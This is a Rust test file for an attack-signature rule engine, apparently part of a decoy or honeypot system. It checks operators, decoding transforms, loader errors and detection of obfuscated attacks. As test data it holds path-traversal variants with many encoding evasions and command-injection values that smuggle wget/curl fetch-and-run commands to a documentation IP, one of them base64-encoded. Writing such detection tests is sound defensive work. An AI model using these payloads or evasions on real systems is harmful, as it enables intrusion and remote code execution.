//! The signature language: every operator, transform and field; loader errors; obfuscation
//! variants and near misses.

mod common;

use std::net::IpAddr;

use common::*;
use rsh_attrib::*;
use rsh_base::{CapturedCredential, CapturedSecret};

fn sig(cond: &str) -> Attributor {
    attributor_from(&format!(
        "version: 1\nsignatures:\n  - id: t\n    when: {cond}\n    yields: {{ stage: check, confidence: 0.5 }}\n"
    ))
}

fn holds(cond: &str, obs: &Observation) -> bool {
    matched(&sig(cond).attribute(obs), "t")
}

#[track_caller]
fn yes(cond: &str, obs: &Observation) {
    assert!(holds(cond, obs), "expected match: {cond}");
}

#[track_caller]
fn no(cond: &str, obs: &Observation) {
    assert!(!holds(cond, obs), "expected no match: {cond}");
}

#[test]
fn string_operators() {
    let o = http("GET", b"/Admin/Login.php?x=1");
    yes("{field: http.path, equals: /Admin/Login.php}", &o);
    no("{field: http.path, equals: /admin/login.php}", &o);
    yes(
        "{field: http.path, equals: /admin/login.php, case_insensitive: true}",
        &o,
    );
    yes("{field: http.path, prefix: /Admin/}", &o);
    no("{field: http.path, prefix: /Login}", &o);
    yes("{field: http.path, suffix: .php}", &o);
    no("{field: http.path, suffix: .asp}", &o);
    yes("{field: http.path, contains: Login}", &o);
    no("{field: http.path, contains: login}", &o);
    yes(
        "{field: http.path, contains: LOGIN, case_insensitive: true}",
        &o,
    );
    yes("{field: http.method, in: [POST, GET]}", &o);
    no("{field: http.method, in: [POST, PUT]}", &o);
    yes(
        "{field: http.method, in: [post, get], case_insensitive: true}",
        &o,
    );
    yes(
        r#"{field: http.path, regex: '^/admin/\w+\.php$', case_insensitive: true}"#,
        &o,
    );
    no(r#"{field: http.path, regex: '^/admin/'}"#, &o);
}

#[test]
fn byte_operators() {
    let o = Observation {
        protocol: "example-bin".into(),
        payload: vec![0x00, 0xfe, 0x45, 0x47, 0x99, 0x00, 0x01, 0x0a],
        ..Default::default()
    };
    yes("{field: payload, bytes: 'fe 45 47 ?? 00 01'}", &o);
    yes("{field: payload, bytes: 'FE45 47'}", &o);
    no("{field: payload, bytes: 'fe 45 48'}", &o);
    yes("{field: payload, bytes_prefix: '00 fe'}", &o);
    no("{field: payload, bytes_prefix: 'fe 45'}", &o);
    // `??` matches any byte, new line included.
    yes("{field: payload, bytes: '01 ??'}", &o);
}

#[test]
fn numeric_operators() {
    let mut o = with_header(http("GET", b"/"), "Content-Length", b" 123 ");
    o.http.as_mut().unwrap().status = Some(404);
    o.connection.dst_port = Some(8443);
    yes("{field: http.status, eq: 404}", &o);
    yes("{field: http.status, gt: 400}", &o);
    no("{field: http.status, gt: 404}", &o);
    yes("{field: http.status, ge: 404}", &o);
    yes("{field: http.status, lt: 405}", &o);
    no("{field: http.status, lt: 404}", &o);
    yes("{field: http.status, le: 404}", &o);
    yes("{field: http.status, ge: 400, lt: 500}", &o);
    no("{field: http.status, ge: 500, lt: 600}", &o);
    yes("{field: conn.dst_port, eq: 8443}", &o);
    yes("{field: conn.dst_port, equals: 8443}", &o);
    yes("{field: http.header.content-length, gt: 100}", &o);
    // Non-numeric values never satisfy numeric bounds.
    no("{field: http.method, gt: 0}", &o);
}

#[test]
fn exists_and_combinators() {
    let o = with_header(http("GET", b"/x"), "X-Probe", b"1");
    yes("{field: http.header.x-probe, exists: true}", &o);
    no("{field: http.header.x-other, exists: true}", &o);
    yes("{field: http.header.x-other, exists: false}", &o);
    yes(
        "{all: [{field: http.method, equals: GET}, {field: http.path, equals: /x}]}",
        &o,
    );
    no(
        "{all: [{field: http.method, equals: GET}, {field: http.path, equals: /y}]}",
        &o,
    );
    yes(
        "{any: [{field: http.method, equals: POST}, {field: http.path, equals: /x}]}",
        &o,
    );
    no(
        "{any: [{field: http.method, equals: POST}, {field: http.path, equals: /y}]}",
        &o,
    );
    yes("{not: {field: http.method, equals: POST}}", &o);
    no("{not: {field: http.method, equals: GET}}", &o);
    let three = "[{field: http.method, equals: GET}, {field: http.path, equals: /x}, {field: http.path, equals: /y}]";
    yes(&format!("{{at_least: {{n: 2, of: {three}}}}}"), &o);
    no(&format!("{{at_least: {{n: 3, of: {three}}}}}"), &o);
}

#[test]
fn transforms_each() {
    yes(
        "{field: http.path, transforms: [url_decode], contains: a/b}",
        &http("GET", b"/a%2Fb"),
    );
    no("{field: http.path, contains: a/b}", &http("GET", b"/a%2Fb"));
    no(
        "{field: http.path, transforms: [url_decode], contains: a/b}",
        &http("GET", b"/a%252Fb"),
    );
    yes(
        "{field: http.path, transforms: [url_decode_all], contains: a/b}",
        &http("GET", b"/a%252Fb"),
    );
    yes(
        "{field: http.path, transforms: [lowercase], equals: /abc}",
        &http("GET", b"/AbC"),
    );
    yes(
        "{field: http.path, transforms: [normalize_path], equals: /a/c}",
        &http("GET", b"/a/./b/..//c"),
    );
    yes(
        "{field: http.path, transforms: [strip_path_params], equals: /a/b}",
        &http("GET", b"/a;jsessionid=1/b"),
    );
    let b64 = {
        use base64::Engine as _;
        base64::engine::general_purpose::STANDARD.encode("secret-marker")
    };
    yes(
        "{field: http.header.x-data, transforms: [base64_decode], contains: secret-marker}",
        &with_header(http("GET", b"/"), "X-Data", b64.as_bytes()),
    );
    yes(
        "{field: http.param.q, transforms: [hex_decode], equals: /etc/x}",
        &http("GET", b"/?q=2f6574632f78"),
    );
    yes(
        "{field: http.path, transforms: [url_decode, unicode_nfkc], contains: /etc}",
        &http("GET", "/％2e/／ｅｔｃ".as_bytes()),
    );
    yes(
        "{field: http.path, transforms: [url_decode, fold_overlong_utf8], contains: ../}",
        &http("GET", b"/%c0%ae%c0%ae%c0%af"),
    );
    yes(
        "{field: http.body, transforms: [html_entity_decode], contains: '<script>'}",
        &with_body(http("POST", b"/"), b"x=&lt;script&gt;"),
    );
    let mut cmd = Observation {
        protocol: "ssh".into(),
        commands: vec![
            "  wget \t   http://198.51.100.9/x  ".into(),
            "w'g\"et y".into(),
        ],
        banners: vec!["  SSH-2.0-Example_1.0  ".into()],
        ..Default::default()
    };
    yes(
        "{field: command, transforms: [compress_whitespace], equals: 'wget http://198.51.100.9/x'}",
        &cmd,
    );
    yes(
        "{field: command, transforms: [remove_whitespace], equals: 'wgethttp://198.51.100.9/x'}",
        &cmd,
    );
    yes(
        "{field: banner, transforms: [trim], equals: SSH-2.0-Example_1.0}",
        &cmd,
    );
    yes(
        r#"{field: command, transforms: [{remove_chars: "'\""}], prefix: 'wget y'}"#,
        &cmd,
    );
    cmd.commands.push("x".repeat(300));
    yes("{field: command, transforms: [length], gt: 200}", &cmd);
    no("{field: command, transforms: [length], gt: 400}", &cmd);
}

#[test]
fn fields_each() {
    let mut o = with_body(
        with_header(
            with_header(http("POST", b"/p/q?a=1&b=two"), "Host", b"h"),
            "Content-Type",
            b"application/x-www-form-urlencoded",
        ),
        b"c=th+ree",
    );
    {
        let h = o.http.as_mut().unwrap();
        h.status = Some(200);
        h.version = Some("HTTP/1.1".into());
        h.body_sha256 = Some("ab".repeat(32));
        h.path_variants = vec!["/decoded/variant".into()];
        h.query_variants = vec!["a=1&b=two&decoded".into()];
    }
    o.connection = ConnectionFacts {
        src_ip: Some("203.0.113.57".parse::<IpAddr>().unwrap()),
        src_port: Some(51844),
        dst_ip: Some("198.51.100.20".parse().unwrap()),
        dst_port: Some(443),
        transport: Some("tcp".into()),
        tls: Some(true),
        sni: Some("portal.example".into()),
        alpn: Some("h2".into()),
    };
    o.fingerprints.insert("ja4".into(), "t13d_example".into());
    o.decoy = DecoyFacts {
        id: Some("dcy".into()),
        persona: Some("edge-1".into()),
        product: Some("ExampleGate".into()),
        version: Some("1.2.3".into()),
    };
    o.annotations.push(RouteAnnotation {
        pack: Some("pk".into()),
        route: Some("r1".into()),
        stage: Some(Stage::Trigger),
    });
    for c in [
        "{field: protocol, equals: http}",
        "{field: http.method, equals: POST}",
        "{field: http.target, equals: '/p/q?a=1&b=two'}",
        "{field: http.path, equals: /p/q}",
        "{field: http.path, equals: /decoded/variant}",
        "{field: http.query, equals: 'a=1&b=two'}",
        "{field: http.query, suffix: '&decoded'}",
        "{field: http.header.host, equals: h}",
        "{field: http.header_names, equals: Content-Type}",
        "{field: http.header_values, equals: h}",
        "{field: http.header_order, equals: 'Host,Content-Type'}",
        "{field: http.param.b, equals: two}",
        "{field: http.param.c, equals: th ree}",
        "{field: http.args, equals: th ree}",
        "{field: http.body, equals: c=th+ree}",
        "{field: http.body_len, eq: 8}",
        "{field: http.body_sha256, prefix: abab}",
        "{field: http.status, eq: 200}",
        "{field: http.version, equals: HTTP/1.1}",
        "{field: conn.src_ip, equals: 203.0.113.57}",
        "{field: conn.src_port, eq: 51844}",
        "{field: conn.dst_ip, prefix: '198.51.100.'}",
        "{field: conn.dst_port, eq: 443}",
        "{field: conn.transport, equals: tcp}",
        "{field: conn.tls, equals: 'true'}",
        "{field: conn.sni, suffix: .example}",
        "{field: conn.alpn, equals: h2}",
        "{field: fingerprint.ja4, equals: t13d_example}",
        "{field: decoy.product, equals: ExampleGate}",
        "{field: decoy.version, equals: 1.2.3}",
        "{field: decoy.persona, equals: edge-1}",
        "{field: annotation.pack, equals: pk}",
        "{field: annotation.route, equals: r1}",
        "{field: annotation.stage, equals: trigger}",
    ] {
        yes(c, &o);
    }
    let s = Observation {
        protocol: "ssh".into(),
        payload: b"\x01\x02\x03".to_vec(),
        credentials: vec![CapturedCredential {
            mechanism: "password".into(),
            username: Some("root".into()),
            domain: Some("CORP".into()),
            workstation: None,
            secret: CapturedSecret::Plaintext {
                password: "hunter2".into(),
            },
        }],
        ..Default::default()
    };
    for c in [
        "{field: credential.username, equals: root}",
        "{field: credential.password, equals: hunter2}",
        "{field: credential.mechanism, equals: password}",
        "{field: credential.domain, equals: CORP}",
        "{field: payload, bytes: '01 02 03'}",
        "{field: payload_len, eq: 3}",
    ] {
        yes(c, &s);
    }
    no("{field: http.method, exists: true}", &s);
}

#[test]
fn protocol_filter() {
    let a = attributor_from(
        "version: 1\nsignatures:\n  - id: t\n    protocol: ssh\n    when: {field: payload, exists: true}\n    yields: {stage: check, confidence: 0.5}\n",
    );
    let mut o = Observation {
        protocol: "http".into(),
        payload: b"x".to_vec(),
        ..Default::default()
    };
    assert!(!matched(&a.attribute(&o), "t"));
    o.protocol = "SSH".into();
    assert!(matched(&a.attribute(&o), "t"));
}

// ---------------------------------------------------------------------------------------------
// Loader errors
// ---------------------------------------------------------------------------------------------

fn load_err(yaml: &str) -> RuleError {
    let mut lib = Library::new();
    lib.add_yaml("bad.yaml", yaml, &Limits::default())
        .expect_err("expected a load error")
}

const OK_YIELDS: &str = "yields: {stage: check, confidence: 0.5}";

#[test]
fn loader_errors_are_precise() {
    let e = load_err("version: 1\nsignatres: []\n");
    assert!(e.message.contains("unknown field `signatres`"), "{e}");
    assert_eq!(e.line, Some(2));

    let e = load_err("version: 2\n");
    assert!(e.message.contains("unsupported format version 2"), "{e}");
    assert_eq!(e.path.as_deref(), Some("version"));

    let e =
        load_err("version: 1\nsignatures:\n  - id: a\n    when: {field: protocol, equals: x}\n");
    assert!(e.message.contains("missing field `yields`"), "{e}");
    assert_eq!(e.path.as_deref(), Some("signatures[0]"));
    assert_eq!(e.rule.as_deref(), Some("a"));

    let e = load_err(
        "version: 1\nsignatures:\n  - id: first\n    when: {field: protocol, equals: x}\n    yields: {stage: check, confidence: 0.5}\n  - id: second\n    when:\n      all:\n        - field: http.path\n          contans: x\n    yields: {stage: check, confidence: 0.5}\n",
    );
    assert!(e.message.contains("unknown field `contans`"), "{e}");
    assert_eq!(e.rule.as_deref(), Some("second"));
    assert_eq!(e.path.as_deref(), Some("signatures[1].when.all[0]"));
    assert_eq!(e.line, Some(10));
    let shown = e.to_string();
    assert!(shown.starts_with("bad.yaml:10:"), "{shown}");
    assert!(shown.contains("rule `second`"), "{shown}");

    let e = load_err(&format!(
        "version: 1\nsignatures:\n  - id: r\n    when: {{field: http.path, regex: '(unclosed'}}\n    {OK_YIELDS}\n"
    ));
    assert!(e.message.contains("invalid regex"), "{e}");
    assert_eq!(e.rule.as_deref(), Some("r"));
    assert_eq!(e.path.as_deref(), Some("signatures[0].when"));
    assert_eq!(e.line, Some(3), "line of the rule: {e:?}");

    // Validation errors deep in a condition carry the full path.
    let e = load_err(&format!(
        "version: 1\nsignatures:\n  - id: ok\n    when: {{field: protocol, equals: x}}\n    {OK_YIELDS}\n  - id: nested\n    when:\n      all:\n        - field: protocol\n          equals: x\n        - any:\n            - field: http.path\n              contains: a\n            - field: http.path\n              contains: a\n              regex: b\n    {OK_YIELDS}\n"
    ));
    assert!(
        e.message
            .contains("several operators (`contains`, `regex`)"),
        "{e}"
    );
    assert_eq!(e.path.as_deref(), Some("signatures[1].when.all[1].any[1]"));
    assert_eq!(e.rule.as_deref(), Some("nested"));
    assert_eq!(e.line, Some(6));

    let e = load_err(
        "version: 1\nsignatures:\n  - id: c\n    when: {field: protocol, equals: x}\n    yields: {stage: check, confidence: 1.5}\n",
    );
    assert!(
        e.message.contains("confidence must be in (0, 1], got 1.5"),
        "{e}"
    );
    assert_eq!(e.path.as_deref(), Some("signatures[0].yields.confidence"));
    assert_eq!(e.rule.as_deref(), Some("c"));

    let e = load_err(
        "version: 1\nsignatures:\n  - id: t\n    when: {field: protocol, equals: x}\n    yields: {techniques: [T19], confidence: 0.5}\n",
    );
    assert!(e.message.contains("invalid ATT&CK technique `T19`"), "{e}");
    assert_eq!(
        e.path.as_deref(),
        Some("signatures[0].yields.techniques[0]")
    );

    let e = load_err(&format!(
        "version: 1\nsignatures:\n  - id: w\n    when: {{field: protocol, equals: x}}\n    sequence: {{steps: [{{when: {{field: protocol, equals: x}}}}, {{when: {{field: protocol, equals: y}}}}]}}\n    {OK_YIELDS}\n"
    ));
    assert!(e.message.contains("`when` or `sequence`, not both"), "{e}");

    let e = load_err(&format!(
        "version: 1\nsignatures:\n  - id: s\n    sequence: {{steps: [{{when: {{field: protocol, equals: x}}}}]}}\n    {OK_YIELDS}\n"
    ));
    assert!(e.message.contains("at least two steps"), "{e}");
    assert_eq!(e.path.as_deref(), Some("signatures[0].sequence.steps"));

    let e = load_err(
        "version: 1\nsignatures:\n  - id: y\n    when: {field: protocol, equals: x}\n    yields: {confidence: 0.5}\n",
    );
    assert!(
        e.message
            .contains("at least one of vulns, techniques, tool or stage"),
        "{e}"
    );

    let e = load_err(&format!(
        "version: 1\nsignatures:\n  - id: 'bad id'\n    when: {{field: protocol, equals: x}}\n    {OK_YIELDS}\n"
    ));
    assert!(e.message.contains("contains ` `"), "{e}");
    assert_eq!(e.path.as_deref(), Some("signatures[0].id"));

    let e = load_err(&format!(
        "version: 1\nsignatures:\n  - id: d\n    when: {{field: protocol, equals: x}}\n    {OK_YIELDS}\n  - id: d\n    when: {{field: protocol, equals: y}}\n    {OK_YIELDS}\n"
    ));
    assert!(e.message.contains("duplicate rule identifier `d`"), "{e}");
    assert_eq!(e.path.as_deref(), Some("signatures[1]"));

    let e = load_err(&format!(
        "version: 1\nsignatures:\n  - id: u\n    when: {{field: http.path, transforms: [url_decode, rot13], contains: x}}\n    {OK_YIELDS}\n"
    ));
    assert!(e.message.contains("unknown transform `rot13`"), "{e}");
    assert!(e.line.is_some() && e.column.is_some());

    let e = load_err(&format!(
        "version: 1\nsignatures:\n  - id: s2\n    stage: check\n    when: {{field: protocol, equals: x}}\n    {OK_YIELDS}\n"
    ));
    assert!(e.message.contains("unknown field `stage`"), "{e}");

    let e = load_err(&format!(
        "version: 1\nsignatures:\n  - id: k\n    when: {{field: payload, bytes: 'zz'}}\n    {OK_YIELDS}\n"
    ));
    assert!(e.message.contains("expected two hex digits"), "{e}");
}

#[test]
fn duplicate_across_files() {
    let mut lib = Library::new();
    let y = format!(
        "version: 1\nsignatures:\n  - id: same\n    when: {{field: protocol, equals: x}}\n    {OK_YIELDS}\n"
    );
    lib.add_yaml("one.yaml", &y, &Limits::default()).unwrap();
    let e = lib
        .add_yaml("two.yaml", &y, &Limits::default())
        .unwrap_err();
    assert_eq!(e.origin, "two.yaml");
    assert!(e.message.contains("duplicate rule identifier `same`"));
    assert_eq!(lib.signatures().len(), 1, "a failed file adds nothing");
}

#[test]
fn tool_errors() {
    let e = load_err(
        "version: 1\ntools:\n  - id: t\n    name: T\n    indicators:\n      - id: i\n        weight: 0.5\n        when: {field: protocol, equals: x}\n        timing: {min_observations: 5, max_cv: 0.1}\n",
    );
    assert!(
        e.message
            .contains("exactly one of `when`, `sequence` or `timing`"),
        "{e}"
    );
    assert_eq!(e.path.as_deref(), Some("tools[0].indicators[0]"));
    assert_eq!(e.rule.as_deref(), Some("t"));
    let e = load_err(
        "version: 1\ntools:\n  - id: t\n    name: T\n    indicators:\n      - id: i\n        weight: 0.5\n        timing: {min_observations: 2, max_cv: 0.1}\n",
    );
    assert!(e.message.contains("at least 3 observations"), "{e}");
    let e = load_err(
        "version: 1\ntools:\n  - id: t\n    name: T\n    indicators:\n      - {id: i, weight: 0.5, when: {field: protocol, equals: x}}\n      - {id: i, weight: 0.5, when: {field: protocol, equals: y}}\n",
    );
    assert!(e.message.contains("duplicate indicator `i`"), "{e}");
    let e = load_err(
        "version: 1\ntools:\n  - id: t\n    name: T\n    indicators:\n      - {id: i, weight: 0, when: {field: protocol, equals: x}}\n",
    );
    assert!(e.message.contains("weight must be in (0, 1]"), "{e}");
}

#[test]
fn compile_time_limits() {
    let limits = Limits {
        max_literal_len: 8,
        max_condition_depth: 3,
        regex_size_limit: 10_000,
        ..Limits::default()
    };
    let compile = |yaml: &str| -> Result<Attributor, RuleError> {
        let mut lib = Library::new();
        lib.add_yaml("lim.yaml", yaml, &limits)?;
        Attributor::new(
            lib,
            TemplateIndex::default(),
            AttributorConfig {
                limits: limits.clone(),
                ..AttributorConfig::default()
            },
        )
    };
    let e = compile(&format!(
        "version: 1\nsignatures:\n  - id: long\n    when: {{all: [{{field: protocol, equals: x}}, {{field: http.path, contains: '0123456789'}}]}}\n    {OK_YIELDS}\n"
    ))
    .unwrap_err();
    assert!(
        e.message.contains("literal is 10 bytes, the limit is 8"),
        "{e}"
    );
    assert_eq!(e.rule.as_deref(), Some("long"));
    assert_eq!(e.path.as_deref(), Some("when.all[1]"));

    let e = compile(&format!(
        "version: 1\nsignatures:\n  - id: big\n    when: {{field: http.path, regex: '(a{{100}}){{100}}'}}\n    {OK_YIELDS}\n"
    ))
    .unwrap_err();
    assert!(e.message.contains("regex rejected"), "{e}");
    assert_eq!(e.rule.as_deref(), Some("big"));

    let e = compile(&format!(
        "version: 1\nsignatures:\n  - id: deep\n    when: {{not: {{not: {{not: {{field: protocol, equals: x}}}}}}}}\n    {OK_YIELDS}\n"
    ))
    .unwrap_err();
    assert!(
        e.message.contains("nests 4 levels deep, the limit is 3"),
        "{e}"
    );
    assert_eq!(e.path.as_deref(), Some("signatures[0].when"));

    let e = Library::new()
        .add_yaml(
            "huge.yaml",
            &"#".repeat(100),
            &Limits {
                max_rule_file_bytes: 10,
                ..Limits::default()
            },
        )
        .unwrap_err();
    assert!(e.message.contains("the limit is 10"), "{e}");
}

#[test]
fn disabled_signatures_never_match() {
    let a = attributor_from(
        "version: 1\nsignatures:\n  - id: off\n    enabled: false\n    when: {field: protocol, equals: http}\n    yields: {stage: check, confidence: 0.5}\n",
    );
    assert!(!matched(&a.attribute(&http("GET", b"/")), "off"));
    assert_eq!(a.stats().signatures, 0);
}

// ---------------------------------------------------------------------------------------------
// Obfuscation
// ---------------------------------------------------------------------------------------------

const TRAVERSAL: &str = "illustrative-examplegate-traversal";

#[test]
fn obfuscated_variants_all_match() {
    let a = fixture_attributor();
    let variants: &[&[u8]] = &[
        b"/eg-api/download?file=../../eg-secrets.conf",
        b"/eg-api/download?file=%2e%2e%2f%2e%2e%2feg-secrets.conf",
        b"/eg-api/download?file=%2E%2E/%2E%2E/eg-secrets%2Econf",
        b"/eg-api/download?file=%252e%252e%252f%252e%252e%252feg-secrets.conf",
        b"/eg-api/download?file=%25252e%25252e%25252feg-secrets.conf",
        b"/eg-api/download?file=%u002e%u002e%u002feg-secrets.conf",
        b"/eg-api/download?file=%c0%ae%c0%ae%c0%afeg-secrets.conf",
        b"/eg-api/download?file=%e0%80%ae%e0%80%ae/eg-secrets.conf",
        b"/eg-api/download?file=%EF%BC%8E%EF%BC%8E%EF%BC%8Feg-secrets.conf",
        b"/EG-API/Download?file=../../EG-SECRETS.CONF",
        b"/eg-api/download?file=..\\..\\eg-secrets.conf",
        b"/eg-api/download?file=..%5c..%5ceg-secrets.conf",
        b"/eg-api;jsessionid=x/download?file=../eg-secrets.conf",
        b"/eg-api//./download?file=../eg-secrets.conf",
        b"/static/../eg-api/download?file=../eg-secrets.conf",
        b"/%65%67-api/download?file=../eg-secrets.conf",
        b"/eg-api/download?file=../eg-secrets.conf%00.png",
        b"http://decoy.example/eg-api/download?file=../eg-secrets.conf",
    ];
    for v in variants {
        let r = a.attribute(&http("GET", v));
        assert!(
            matched(&r, TRAVERSAL),
            "variant did not match: {}",
            String::from_utf8_lossy(v)
        );
        assert_eq!(r.vulns, vec!["CVE-2099-0001".to_owned()]);
        assert_eq!(r.stage, Some(Stage::Trigger));
    }
}

#[test]
fn near_misses_do_not_match() {
    let a = fixture_attributor();
    let near: &[&[u8]] = &[
        b"/eg-api/download?file=eg-secrets.conf",
        b"/eg-api/download?file=../../other.conf",
        b"/eg-apix/download?file=../../eg-secrets.conf",
        b"/other/eg-api/download?file=../../eg-secrets.conf",
        b"/eg-api/download?file=../../eg-secrets.confx",
        b"/eg-api/download?file=../../eg-secrets-conf",
        b"/eg-api/download?file=.%2e%2e/eg_secrets.conf",
        b"/eg-api/download?file=%2e/eg-secrets.conf",
    ];
    for v in near {
        let r = a.attribute(&http("GET", v));
        assert!(
            !matched(&r, TRAVERSAL),
            "near miss matched: {}",
            String::from_utf8_lossy(v)
        );
    }
}

#[test]
fn command_injection_variants() {
    let a = fixture_attributor();
    let id = "illustrative-examplegate-cmd-download";
    let b64 = {
        use base64::Engine as _;
        base64::engine::general_purpose::STANDARD.encode("curl http://198.51.100.9/x.sh|sh")
    };
    let hits: Vec<Vec<u8>> = vec![
        b"/eg-api/diag/ping?host=127.0.0.1;wget%20http://198.51.100.9/x".to_vec(),
        b"/eg-api/diag/ping?host=127.0.0.1%7C%20curl%20-s%20http://198.51.100.9/x".to_vec(),
        b"/eg-api/diag/ping?host=127.0.0.1;w'g'et+http://198.51.100.9/x".to_vec(),
        b"/EG-API/diag/./ping?host=x%60wget%09%09http://198.51.100.9/x%60".to_vec(),
        format!(
            "/eg-api/diag/ping?host=127.0.0.1&cmd={}",
            b64.replace('+', "%2B")
        )
        .into_bytes(),
    ];
    for t in &hits {
        assert!(
            matched(&a.attribute(&http("GET", t)), id),
            "no match: {}",
            String::from_utf8_lossy(t)
        );
    }
    let misses: &[&[u8]] = &[
        b"/eg-api/diag/ping?host=127.0.0.1",
        b"/eg-api/diag/ping?host=wget.example.org",
        b"/eg-api/diag/pong?host=127.0.0.1;wget%20http://198.51.100.9/x",
    ];
    for t in misses {
        assert!(
            !matched(&a.attribute(&http("GET", t)), id),
            "near miss matched: {}",
            String::from_utf8_lossy(t)
        );
    }
    // Form body arguments count too.
    let o = with_body(
        with_header(
            http("POST", b"/eg-api/diag/ping"),
            "Content-Type",
            b"application/x-www-form-urlencoded; charset=UTF-8",
        ),
        b"host=1%3Bcurl+http%3A%2F%2F198.51.100.9%2Fx",
    );
    let r = a.attribute(&o);
    assert!(matched(&r, id));
    assert_eq!(r.stage, Some(Stage::PayloadDelivery));
    assert_eq!(r.tool.as_deref(), Some("illustrative-dropper"));
}
